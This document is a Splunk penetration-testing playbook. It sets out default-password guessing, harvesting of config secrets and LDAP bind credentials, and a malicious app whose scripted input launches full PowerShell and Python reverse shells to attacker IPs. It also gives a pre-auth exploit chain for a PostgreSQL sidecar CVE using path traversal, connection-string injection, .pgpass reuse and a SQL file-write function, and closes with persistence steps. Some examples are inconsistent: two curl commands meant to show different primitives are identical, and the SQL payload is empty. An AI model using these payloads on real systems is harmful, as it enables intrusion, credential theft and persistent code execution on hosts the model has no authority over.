# Splunk (8000 / 8089) Pentest Field Playbook

## Target Profile

| Item | Value |
|---|---|
| Product | Splunk Enterprise / Splunkd |
| Web UI | TCP 8000 |
| Management API (splunkd) | TCP 8089 |
| Sidecar (PostgreSQL) | loopback + exposed via web proxy on 8000 |
| Key config files | `$SPLUNK_HOME/etc/system/local/authentication.conf`, `etc/system/local/server.conf`, `etc/auth/splunk.secret` |
| Key app files | `app/default/inputs.conf`, `app/local/inputs.conf`, `app/bin/` |
| Service identity | `splunk` OS account (Linux) / Splunk service account (Windows) — all app scripts and DB writes inherit it |
| Auth model | Modern releases require an admin password set at install; legacy "Free" license builds exposed the UI/API without authentication. **Verify the active license and release docs — do not assume 8089 is open.** |

## When to use

Reach for this playbook when the target exposes 8000/8089, when a `Server: Splunk` banner is observed on 8089, or when a Splunk host is reachable over SSH/rsh and `$SPLUNK_HOME` is readable.

---

## Service Fingerprinting

**When to use:** First contact with 8000 or 8089; to confirm the product and locate the management API before attempting any deeper interaction.

1. Probe both ports for banner and TLS state.

```
curl -kis https://TARGET:8089/services/server/info
curl -kis https://TARGET:8000/
```

2. Enumerate the web services tree. Expect `auth/login` to exist on patched builds.

```
curl -kis 'https://TARGET:8089/services?output_mode=json' -u admin:PASSWORD
curl -kis 'https://TARGET:8000/services/server/info?output_mode=json'
```

3. Check whether the UI is reachable without credentials (older Free-license builds).

```
curl -kis 'https://TARGET:8000/en-US/splunkd/__raw/v1/postgres/health'
```

4. Record version from `server/info` output; version gates every technique below.

---

## License and Authentication Posture Review

**When to use:** Splunk is exposed beyond the host itself and you need to justify risk before escalation. Old trials could be downgraded to a limited Free license; the Free license historically disabled authentication.

| Finding | Action |
|---|---|
| UI/API answers without credentials | Attempt benign authenticated-free read; treat as pre-auth exposure, escalate immediately |
| `authentication.conf` readable on host | Enumerate auth backends, roles, and whether an LDAP `bindDNpassword` is stored |
| Weak local admin password | Rotate/escalate; do not test against production admin accounts without written scope |

Precondition: host access to `$SPLUNK_HOME` for the file-level checks; network-only for the unauthenticated probes.

---

## Credential Weakness Testing

**When to use:** Authorized password audit of the Splunk admin account.

1. Test the small set of passwords operators actually leave behind: `admin:changeme` (legacy installs), `admin:admin`, `admin:Welcome`, `admin:Password123`, `admin:splunk`.

```
curl -kis -u admin:changeme 'https://TARGET:8089/services/authentication/current_user?output_mode=json'
curl -kis -u admin:Password123 'https://TARGET:8089/services/authentication/current_user?output_mode=json'
```

2. On success, confirm the effective role.

```
curl -kis -u admin:Password123 'https://TARGET:8089/services/authentication/current_user?output_mode=json'
```

Precondition: written scope for credential testing against the admin account; current installs force a password at setup, so expect failure.

---

## Local Credential and App Evidence

**When to use:** You have host access to `$SPLUNK_HOME` and need to establish what secrets and executables the Splunk service account can reach.

1. Locate and record permissions of the sensitive config set.

```
ls -l "$SPLUNK_HOME/etc/system/local/authentication.conf" "$SPLUNK_HOME/etc/system/local/server.conf" "$SPLUNK_HOME/etc/auth/splunk.secret"
```

2. Note `splunk.secret` protects some configuration credentials (including encrypted values). An encrypted `authentication.conf` value still requires the matching instance key, and backup copies may carry older, distinct values — collect several candidates before assuming a secret is recoverable.

3. Enumerate candidate secret copies and key files.

```
find "$SPLUNK_HOME" -name 'splunk.secret*' -o -name 'authentication.conf*' -o -name 'server.conf*' 2>/dev/null
```

4. Extract the LDAP bind credential shape if present.

```
grep -iE 'bindDN|bindDNpassword|ldap' "$SPLUNK_HOME/etc/system/local/authentication.conf"
```

5. Check for other accounts in the file — a recovered application password is **not** automatically a Windows account password.

6. Inspect scripted-input readiness in every app.

```
grep -rn 'script://' "$SPLUNK_HOME/etc/apps"/*/default/inputs.conf "$SPLUNK_HOME/etc/apps"/*/local/inputs.conf 2>/dev/null
ls -l "$SPLUNK_HOME/etc/apps"/*/bin 2>/dev/null
```

7. Execution of a `script://` stanza also requires: the input to be enabled (`disabled = 0`), the ability to deploy or modify the app, and a Splunk service identity with interesting privileges. Record each of these three separately.

---

## Custom App Deployment for Code Execution

**When to use:** You have a Splunk account permitted to install apps (or filesystem write access to an app directory) and need a controlled execution proof.

Preconditions (all must hold):
- App-install privileges via the UI, or write access to `$SPLUNK_HOME/etc/apps/<app>/`.
- A `script://` input enabled with `disabled = 0` and a short interval.
- An interpreter present on the host: shell, PowerShell, batch, or the Python runtime bundled with that Splunk release (version/platform specific).
- Script runs as the Splunk service account — not root.

1. Build the app layout.

```
splunk_shell/
├── bin (reverse shell scripts)
└── default (inputs.conf configuration)
```

2. Write `default/inputs.conf` with the enabling keys.

```
[script://./bin/run.sh]
disabled = 0
interval = 10
source = reverse_shell
```

3. Place the payload in `bin/`. Use a benign marker first (write a file to `/tmp`), then a listener.

Windows PowerShell launcher (`bin/run.ps1`):

```powershell
$client = New-Object System.Net.Sockets.TCPClient('10.10.10.10',443);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
$sendback = (iex $data 2>&1 | Out-String );
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
$stream.Write($sendbyte,0,$sendbyte.Length);
$stream.Flush()
};
$client.Close()
```

Linux Python payload (`bin/rev.py`):

```python
import sys, socket, os, pty
ip = "10.10.14.15"
port = "443"
s = socket.socket()
s.connect((ip, int(port)))
[os.dup2(s.fileno(), fd) for fd in (0, 1, 2)]
pty.spawn('/bin/bash')
```

4. Start a listener on the attacker host.

```
nc -lvnp 443
```

5. Package and upload the app through the Splunk interface (Apps → Install App from Package), or copy the directory into `$SPLUNK_HOME/etc/apps/`.

6. Wait for the `interval` trigger; execution is automatic on enablement, so no user interaction is needed.

7. Confirm the execution identity and privileges inside the callback (`id`, `whoami`), then pivot to privilege escalation review for the Splunk service account (see the Linux Splunk LPE / persistence follow-up).

---

## PostgreSQL Sidecar Pre-Auth Recovery API (CVE-2026-20253)

**When to use:** Splunk Enterprise build includes the packaged PostgreSQL sidecar and the web proxy exposes `/en-US/splunkd/__raw/v1/postgres/`. Applicable only to affected deployments — confirm the release is in scope for CVE-2026-20253 / SVD-2026-0603 before relying on it.

Root cause to keep in mind: the sidecar binds to loopback, but the web proxy forwards requests to it, the recovery handlers do not enforce application authentication, and an arbitrary Basic-auth username is passed straight to PostgreSQL client programs. A loopback bind is not a security boundary here.

1. On the host, locate the packaged Go binary and confirm loopback listeners.

```
find /opt/splunk/var/run/supervisor/pkg-run -type f -name splunk-postgres -print
ss -lntp | grep splunk-postgres
strings /path/to/splunk-postgres | grep -E '/v1/postgres/(health|recovery|status)'
```

2. Note the route family: `health`, `recovery`, `status` under `/v1/postgres/`.

---

### Non-Destructive Access Check

**When to use:** Confirm reachability of the recovery handlers before sending anything that writes.

1. Send an empty POST with an arbitrary Basic credential and read the status code.

```
curl -kis -X POST \
'http://TARGET:8000/en-US/splunkd/__raw/v1/postgres/recovery/backup' \
-H 'Authorization: Basic ZGFnOg==' # dag:
```

2. Interpret the result:

| Response | Meaning |
|---|---|
| `400` + `Failed to decode` | Request reached the handler — vulnerable path is live |
| `401` | Proxy blocked the request — not exploitable as-is |
| anything else | Manual review: sidecar absent or disabled |

---

### Backup Primitives — Path Traversal and libpq Connection-String Injection

**When to use:** The access check returned `400`/`Failed to decode`. Two independent primitives live in the backup handler, which effectively runs `pg_dump -h localhost -p <port> -w -U <basic-user> -f <backupFile> -Fc <database>`.

| Field | Reaches | Abuse |
|---|---|---|
| `backupFile` | `pg_dump -f` with no confinement to the package dir | Absolute path or `../` creates/truncates any file writable by the Splunk OS account — **works even when DB auth later fails** |
| `database` | Final database-name argument | libpq connection strings are accepted there; their values override conflicting CLI options (e.g. `hostaddr=` beats the fixed `-h localhost`) → outbound PostgreSQL connection |
| Basic-auth username | `-U` | `-w` disables password prompts, so a controlled PostgreSQL server with a lab-only trust rule can dump attacker-controlled objects into a local custom-format archive |

1. Establish the traversal write primitive first (write an empty or marker file to a scratch path).

```
curl -ks 'http://TARGET:8000/en-US/splunkd/__raw/v1/postgres/recovery/backup' \
-H 'Authorization: Basic dGVzdDo=' -H 'Content-Type: application/json' \
--data '{"database":"hostaddr=192.0.2.20 dbname=lab","backupFile":"/tmp/lab.dump"}'
```

2. Substituting `backupFile` with an absolute target path outside the package directory demonstrates the arbitrary-write primitive independently of the injection primitive.

3. Substitute `database` with a libpq connection string to redirect the dump at your controlled listener.

```
curl -ks 'http://TARGET:8000/en-US/splunkd/__raw/v1/postgres/recovery/backup' \
-H 'Authorization: Basic dGVzdDo=' -H 'Content-Type: application/json' \
--data '{"database":"hostaddr=192.0.2.20 dbname=lab","backupFile":"/tmp/lab.dump"}'
```

4. The controlled server must permit a lab-only trust rule for the injected user, and the archive must be saved locally as a custom-format dump (`-Fc`).

---

### Restore Chain — Passfile Reuse and Archive Side Effects

**When to use:** You have a saved custom-format archive and need to restore it locally without knowing the local database password.

The restore handler runs `pg_restore -h localhost -p <port> -w -U <basic-user> -d <database> -Fc <backupFile>`. libpq supports `passfile`, so an injected connection string can select Splunk's readable `/opt/splunk/var/packages/data/postgres/.pgpass`; the username stored there authenticates locally without the password ever leaving the target.

1. Inject the passfile path and restore the archive.

```
curl -ks 'http://TARGET:8000/en-US/splunkd/__raw/v1/postgres/recovery/restore' \
-H 'Authorization: Basic cG9zdGdyZXNfYWRtaW46' -H 'Content-Type: application/json' \
--data '{"database":"dbname=template1 passfile=/opt/splunk/var/packages/data/postgres/.pgpass","backupFile":"/tmp/lab.dump"}'
```

2. Confirm the `.pgpass` exists and is readable by the Splunk OS account.

```
ls -l /opt/splunk/var/packages/data/postgres/.pgpass
```

3. A custom-format archive can recreate functions, constraints, and table data. To convert restore into a controlled file write, prepare the attacker-controlled database with a `SECURITY DEFINER` function that turns bytes into a large object and calls server-side `lo_export`, plus a `CHECK` constraint that invokes it during row restoration.

```sql
CREATE FUNCTION ht_write(i int) RETURNS boolean
LANGUAGE plpgsql VOLATILE SECURITY DEFINER AS $$
DECLARE obj oid;
BEGIN
obj := lo_from_bytea(0, decode(' ', 'hex'));
PERFORM lo_export(obj, '/path/writable/by/service');
RETURN true;
END $$;
CREATE TABLE ht_trigger(i int CHECK (ht_write(i)));
INSERT INTO ht_trigger VALUES (1);
```

4. Verify the restored object and the resulting file write on the target.

5. Full chain to code execution: (a) backup endpoint connects to your controlled PostgreSQL server and stores the malicious archive locally; (b) restore endpoint replays that archive into the local instance using the installed passfile; (c) the restored CHECK constraint exports the chosen bytes to a path writable by the service account; (d) overwrite a Python module or a scripted input that Splunk later executes → code execution as the `splunk` account. This chain does **not** by itself demonstrate root compromise.

Required conditions for the full chain:

| Condition | Check |
|---|---|
| Outbound access from target to your PostgreSQL listener | `nc -vz 192.0.2.20 5432` from the target host |
| Privileges for restored objects and large-object functions | Superuser or `pg_write_server_files` in the controlled DB |
| A usable local passfile entry | `.pgpass` readable by the Splunk account, matching username |
| Writable execution target | e.g. `$SPLUNK_HOME/etc/apps/<app>/bin/` or a Python module path |

---

## Escalation and Persistence

**When to use:** Code execution as the Splunk service account has been confirmed and you need host-level access.

1. Enumerate the service account's privileges: passwordless sudo rules, writable systemd units, cron/splunkd scheduled tasks, and write access to scripts Splunk executes at startup.
2. Establish persistence inside Splunk rather than relying on the OS: deploy an app with an enabled `script://` input, or an alert action that runs a script — both re-fire under Splunk's scheduler.
3. Record which account owns the resulting process and whether it can be upgraded to root separately.
